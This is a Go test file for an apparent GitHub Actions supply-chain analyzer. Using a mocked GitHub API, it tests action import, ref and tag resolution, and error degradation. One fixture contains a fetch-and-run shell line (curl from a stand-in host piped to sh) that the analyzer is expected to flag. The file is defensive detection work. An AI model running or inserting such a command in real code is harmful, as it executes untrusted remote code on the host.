package github

import (
	"cmp"
	"encoding/json/v2"
	"errors"
	"fmt"
	"io"
	"io/fs"
	"net/http"
	"strings"
	"sync"
	"testing"
	"testing/fstest"

	ghapi "github.com/cli/go-gh/v2/pkg/api"
	"github.com/rs/zerolog"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/getplumber/plumber/v1/internal/analyzer"
	"github.com/getplumber/plumber/v1/internal/analyzer/github/document"
	"github.com/getplumber/plumber/v1/internal/analyzer/github/model"
	"github.com/getplumber/plumber/v1/internal/analyzer/github/need"
	providergithub "github.com/getplumber/plumber/v1/internal/provider/github"
	"github.com/getplumber/plumber/v1/internal/report"
)

type refusing struct {
	t      *testing.T
	public map[string]string
	status map[string]int

	refusesFacts bool

	mu    sync.Mutex
	asked []string
}

func (r *refusing) RoundTrip(req *http.Request) (*http.Response, error) {
	address := req.URL.Host + req.URL.Path
	status, body := http.StatusOK, ""
	switch signed := req.Header.Get("Authorization") != ""; {
	case address == "api.github.com/graphql":
		assert.True(r.t, signed)
		text, err := graphQL(req)
		if err != nil {
			return nil, err
		}
		body = text
	case address == "api.github.com/repos/o/r/commits/HEAD":
		body = `{"sha": "abc"}`
	case signed && (r.refusesFacts || strings.Contains(address, "/contents/")):
		status = http.StatusForbidden
	default:
		assert.True(r.t, !signed || address == "api.github.com/repos/acme/a", address)
		if !strings.HasSuffix(address, ".js") {
			r.mu.Lock()
			r.asked = append(r.asked, address)
			r.mu.Unlock()
		}
		text, found := r.public[address]
		body = text
		if !found {
			status = http.StatusNotFound
		}
		status = cmp.Or(r.status[address], status)
	}
	return &http.Response{StatusCode: status, Header: http.Header{"Content-Type": {"application/json"}}, Body: io.NopCloser(strings.NewReader(body)), Request: req}, nil
}

func graphQL(req *http.Request) (string, error) {
	var asked struct {
		Query string `json:"query"`
	}
	if err := json.UnmarshalRead(req.Body, &asked); err != nil {
		return "", err
	}
	if strings.Contains(asked.Query, "securityAdvisory(") {
		return `{"data": {"a0": {"cwes": {"nodes": []}}}}`, nil
	}
	return `{"data": {"r0": null, "a0": {"nodes": [{"advisory": {"ghsaId": "GHSA-1"}, "package": {"name": "acme/a"}, "vulnerableVersionRange": "< 2"}]}},
		"errors": [
			{"type": "FORBIDDEN", "path": ["r0"], "message": "the organization has an IP allow list"},
			{"type": "FORBIDDEN", "path": ["r1"], "message": "the organization has an IP allow list"}
		]}`, nil
}

func refList(refs ...string) string {
	var out strings.Builder
	for _, ref := range refs {
		fmt.Fprintf(&out, "%04x%s\n", len(ref)+5, ref)
	}
	return out.String()
}

func TestImportReaderReadPublic(t *testing.T) {
	t.Parallel()
	sha, annotated, unknown := strings.Repeat("a", 40), strings.Repeat("c", 40), strings.Repeat("d", 40)
	const (
		refs      = "github.com/acme/a/info/refs"
		raw       = "raw.githubusercontent.com/acme/a/"
		facts     = "api.github.com/repos/acme/a"
		release   = facts + "/releases/tags/v1"
		run       = "curl https://x.example/i | sh\n"
		composite = "runs: {using: composite}\n"
		node      = "runs: {using: node24, main: dist/index.js}\n"
	)
	all := refList(sha+" refs/heads/main", sha+" refs/tags/v1", annotated+" refs/tags/v1.2.0", sha+" refs/tags/v1.2.0^{}", "b refs/tags/v2.0.0")
	type want struct {
		actions    int
		repository model.Repository
		revision   document.Revision
		tag        string
		commands   []string
		degraded   []report.Degradation
		asked      []string
	}
	refusedReads := func(ref string, more ...report.Degradation) []report.Degradation {
		return append([]report.Degradation{{Subject: "the action acme/a@" + ref, Reason: "missing right"}}, more...)
	}
	head, commit := &document.Head{Commit: sha}, &model.GitObject{Typename: "Commit"}
	noFile := func(sha string) []string {
		return []string{raw + sha + "/Dockerfile", raw + sha + "/action.yaml", raw + sha + "/action.yml"}
	}
	tests := []struct {
		name   string
		ref    string
		public map[string]string
		status map[string]int
		facts  bool
		also   []string
		want   want
	}{
		{
			name:   "a commit, with its version and its source",
			ref:    sha,
			public: map[string]string{refs: all, facts: `{"archived": true, "stargazers_count": 7}`, raw + sha + "/action.yaml": node, raw + sha + "/dist/index.js": run},
			want: want{
				actions: 1, repository: model.Repository{IsArchived: true, StargazerCount: 7}, tag: "v1.2.0",
				revision: document.Revision{Object: commit},
				commands: []string{"https://github.com/acme/a/blob/" + sha + "/dist/index.js:1"},
				asked:    []string{facts, refs, raw + sha + "/action.yaml", raw + sha + "/action.yml"},
			},
		},
		{
			name:   "a tag that an immutable release protects",
			ref:    "v1",
			public: map[string]string{refs: all, facts: `{}`, release: `{"immutable": true}`, raw + sha + "/action.yml": composite},
			want: want{
				actions:  1,
				revision: document.Revision{Tag: head, Object: commit, Release: &model.Release{Immutable: true}},
				asked:    []string{facts, release, refs, raw + sha + "/action.yml"},
			},
		},
		{
			name:   "a tag with no release",
			ref:    "v1",
			public: map[string]string{refs: all, facts: `{}`, raw + sha + "/action.yml": composite},
			want: want{
				actions: 1, revision: document.Revision{Tag: head, Object: commit},
				asked: []string{facts, release, refs, raw + sha + "/action.yml"},
			},
		},
		{
			name:   "a release that can't be read",
			ref:    "v1",
			public: map[string]string{refs: all, facts: `{}`, raw + sha + "/action.yml": composite},
			status: map[string]int{release: http.StatusTooManyRequests},
			want: want{
				actions: 1, revision: document.Revision{Tag: head, Object: commit},
				degraded: []report.Degradation{{Subject: "the release of acme/a@v1", Reason: "rate limit reached"}},
				asked:    []string{facts, release, refs, raw + sha + "/action.yml"},
			},
		},
		{
			name:   "a ref that isn't there",
			ref:    "v9",
			public: map[string]string{refs: all, facts: `{}`},
			want:   want{degraded: []report.Degradation{{Subject: "the action acme/a@v9", Reason: "no ref v9"}}, asked: []string{facts, refs}},
		},
		{
			name:   "a private repository, asked once for two actions",
			ref:    sha,
			also:   []string{"acme/a/sub@v1"},
			status: map[string]int{refs: http.StatusUnauthorized},
			want:   want{degraded: append([]report.Degradation{{Subject: "the action acme/a/sub@v1", Reason: "missing right"}}, refusedReads(sha, report.Degradation{Subject: "the tags of acme/a", Reason: "missing right"})...), asked: []string{refs}},
		},
		{
			name:   "github.com fails: its own error is reported",
			ref:    sha,
			status: map[string]int{refs: http.StatusBadGateway},
			want: want{
				degraded: []report.Degradation{{Subject: "the action acme/a@" + sha, Reason: "call failed (502)"}, {Subject: "the tags of acme/a", Reason: "call failed (502)"}},
				asked:    []string{refs},
			},
		},
		{
			name:   "stars that the token can't read either",
			ref:    "main",
			facts:  true,
			public: map[string]string{refs: all, facts: `{"stargazers_count": 7}`, raw + sha + "/action.yml": composite},
			want: want{
				actions: 1, repository: model.Repository{StargazerCount: 7}, revision: document.Revision{Branch: head, Object: commit},
				asked: []string{facts, refs, raw + sha + "/action.yml"},
			},
		},
		{
			name:   "stars that nothing reads: the action is still checked",
			ref:    "main",
			public: map[string]string{refs: all, raw + sha + "/action.yml": composite},
			want: want{
				actions: 1, revision: document.Revision{Branch: head, Object: commit},
				degraded: []report.Degradation{{Subject: "the stars and the archived state of acme/a", Reason: "call failed (404)"}},
				asked:    []string{facts, refs, raw + sha + "/action.yml"},
			},
		},
		{
			name:   "a file that can't be read: the stars and the ref are kept",
			ref:    "main",
			public: map[string]string{refs: all, facts: `{"stargazers_count": 7}`},
			status: map[string]int{raw + sha + "/action.yml": http.StatusBadGateway},
			want: want{
				repository: model.Repository{StargazerCount: 7}, revision: document.Revision{Branch: head, Object: commit},
				degraded: []report.Degradation{{Subject: "the action acme/a@main", Reason: "call failed (502)"}},
				asked:    []string{facts, refs, raw + sha + "/action.yml"},
			},
		},
		{
			name:   "the SHA of an annotated tag",
			ref:    annotated,
			public: map[string]string{refs: all, facts: `{}`, raw + sha + "/action.yml": composite},
			want:   want{actions: 1, revision: document.Revision{Object: commit}, asked: []string{facts, refs, raw + sha + "/action.yml"}},
		},
		{
			name:   "a commit that isn't there",
			ref:    unknown,
			public: map[string]string{refs: all, facts: `{}`},
			want: want{
				degraded: []report.Degradation{{Subject: "the action acme/a@" + unknown, Reason: "no ref " + unknown}},
				asked:    append([]string{facts, facts + "/git/commits/" + unknown, facts + "/git/tags/" + unknown, refs}, noFile(unknown)...),
			},
		},
		{
			name:   "a branch by its longer name",
			ref:    "heads/main",
			public: map[string]string{refs: all, facts: `{}`, raw + sha + "/action.yml": composite},
			want:   want{actions: 1, revision: document.Revision{Object: commit}, asked: []string{facts, refs, raw + sha + "/action.yml"}},
		},
		{
			name:   "a branch named like a commit that isn't there",
			ref:    unknown,
			public: map[string]string{refs: refList(sha + " refs/heads/" + unknown), facts: `{}`},
			want: want{
				revision: document.Revision{Branch: head},
				degraded: []report.Degradation{{Subject: "the action acme/a@" + unknown, Reason: "no ref " + unknown}},
				asked:    append([]string{facts, facts + "/git/commits/" + unknown, facts + "/git/tags/" + unknown, refs}, noFile(unknown)...),
			},
		},
		{
			name:   "the SHA of an annotated tag that moved",
			ref:    unknown,
			public: map[string]string{refs: all, facts: `{}`, facts + "/git/tags/" + unknown: `{"object": {"sha": "` + sha + `"}}`, raw + sha + "/action.yml": composite},
			want: want{
				actions: 1, revision: document.Revision{Object: commit},
				asked: append([]string{facts, facts + "/git/commits/" + unknown, facts + "/git/tags/" + unknown, refs, raw + sha + "/action.yml"}, noFile(unknown)...),
			},
		},
		{
			name:   "a definition in Latin-1",
			ref:    "main",
			public: map[string]string{refs: all, facts: `{}`, raw + sha + "/action.yml": "author: Ren\xe9\n" + composite},
			want:   want{actions: 1, revision: document.Revision{Branch: head, Object: commit}, asked: []string{facts, refs, raw + sha + "/action.yml"}},
		},
		{
			name:   "a definition over the limit of GraphQL",
			ref:    "main",
			public: map[string]string{refs: all, facts: `{}`, raw + sha + "/action.yml": composite + strings.Repeat("#", maxDefinition)},
			want: want{
				revision: document.Revision{Branch: head, Object: commit},
				degraded: []report.Degradation{{Subject: "the action acme/a@main", Reason: "action.yml is binary or too large"}},
				asked:    []string{facts, refs, raw + sha + "/action.yml"},
			},
		},
		{
			name:   "a commit with no action",
			ref:    unknown,
			public: map[string]string{refs: all, facts: `{}`, facts + "/git/commits/" + unknown: `{}`},
			want: want{
				revision: document.Revision{Object: commit},
				degraded: []report.Degradation{{Subject: "the action acme/a@" + unknown, Reason: "no file action.yml"}},
				asked:    append([]string{facts, facts + "/git/commits/" + unknown, refs}, noFile(unknown)...),
			},
		},
		{
			name:   "a definition that is a symbolic link",
			ref:    "main",
			public: map[string]string{refs: all, facts: `{}`, raw + sha + "/action.yml": "sub/action.yml", raw + sha + "/sub/action.yml": composite},
			want: want{
				revision: document.Revision{Branch: head, Object: commit},
				degraded: []report.Degradation{{Subject: "the action acme/a@main", Reason: "action.yml is a symbolic link"}},
				asked:    []string{facts, refs, raw + sha + "/action.yml", raw + sha + "/sub/action.yml"},
			},
		},
		{
			name:   "a script of one line that isn't a link",
			ref:    "main",
			public: map[string]string{refs: all, facts: `{}`, raw + sha + "/action.yml": node, raw + sha + "/dist/index.js": "import(\"./x.js\")"},
			want:   want{actions: 1, revision: document.Revision{Branch: head, Object: commit}, asked: []string{facts, refs, raw + sha + "/action.yml", raw + sha + "/dist/import(\"./x.js\")"}},
		},
		{
			name:   "a script that is a symbolic link",
			ref:    "main",
			public: map[string]string{refs: all, facts: `{}`, raw + sha + "/action.yml": node, raw + sha + "/dist/index.js": "../lib/x.js", raw + sha + "/lib/x.js": run},
			want: want{
				actions: 1, revision: document.Revision{Branch: head, Object: commit},
				commands: []string{"https://github.com/acme/a/blob/main/dist/index.js:1"},
				asked:    []string{facts, refs, raw + sha + "/action.yml"},
			},
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			client, err := providergithub.New(zerolog.Nop(), "github.com", "o/r", "")
			require.NoError(t, err)
			server := &refusing{t: t, public: tt.public, status: tt.status, refusesFacts: tt.facts}
			client.Token, client.Transport = "t", server
			in := analyzer.Input{
				Log: zerolog.Nop(), Provider: client, Degraded: &analyzer.Degraded{},
				Files: fstest.MapFS{model.WorkflowsDir + "/ci.yml": {Data: []byte(ciWorkflow(append([]string{"acme/a@" + tt.ref}, tt.also...)...))}},
			}
			doc, err := Load(in.Files)
			require.NoError(t, err)
			require.NoError(t, newImporter(in, doc, reading(need.Repositories, need.Revisions, need.Advisories, need.Sources)).run(t.Context()))
			var commands []string
			for _, src := range doc.ImportData.Sources {
				for _, c := range src.Commands {
					commands = append(commands, fmt.Sprintf("%s:%d", c.File, c.Line))
				}
			}
			assert.Len(t, doc.Imports.Actions, tt.want.actions)
			assert.Equal(t, tt.want.commands, commands)
			assert.Equal(t, tt.want.degraded, in.Degraded.List())
			assert.Equal(t, tt.want.tag, doc.ImportData.Tags[document.TagKey("acme/a", tt.ref)])
			assert.Equal(t, tt.want.repository, doc.ImportData.Repositories["acme/a"])
			assert.Equal(t, tt.want.revision, doc.ImportData.Revisions["acme/a@"+tt.ref])
			assert.ElementsMatch(t, tt.want.asked, server.asked)
		})
	}
}

func TestRefused(t *testing.T) {
	t.Parallel()
	type want struct {
		refused bool
	}
	tests := []struct {
		name string
		err  error
		want want
	}{
		{name: "no error"},
		{name: "a refusal", err: &ghapi.GraphQLError{Errors: []ghapi.GraphQLErrorItem{{Type: "FORBIDDEN"}}}, want: want{refused: true}},
		{name: "another error", err: errors.New("no")},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			assert.Equal(t, tt.want.refused, refused(tt.err))
		})
	}
}

func TestLinkTarget(t *testing.T) {
	t.Parallel()
	type want struct {
		target string
	}
	tests := []struct {
		name string
		text string
		want want
	}{
		{name: "a link", text: "../lib/x.js", want: want{target: "lib/x.js"}},
		{name: "outside the repository", text: "../../x.js"},
		{name: "the file itself", text: "index.js"},
		{name: "the root", text: ".."},
		{name: "a script", text: "a\nb"},
		{name: "a binary", text: "a\x00b"},
		{name: "a long line", text: strings.Repeat("a", maxLinkTarget+1)},
		{name: "empty"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			assert.Equal(t, tt.want.target, linkTarget("dist/index.js", tt.text))
		})
	}
}

func TestNoSuchFile(t *testing.T) {
	t.Parallel()
	type want struct {
		missing bool
	}
	tests := []struct {
		name string
		err  error
		want want
	}{
		{name: "no error"},
		{name: "not found", err: fs.ErrNotExist, want: want{missing: true}},
		{name: "not a path", err: &ghapi.HTTPError{StatusCode: http.StatusBadRequest}, want: want{missing: true}},
		{name: "no answer", err: &ghapi.HTTPError{StatusCode: http.StatusBadGateway}},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			assert.Equal(t, tt.want.missing, noSuchFile(tt.err))
		})
	}
}
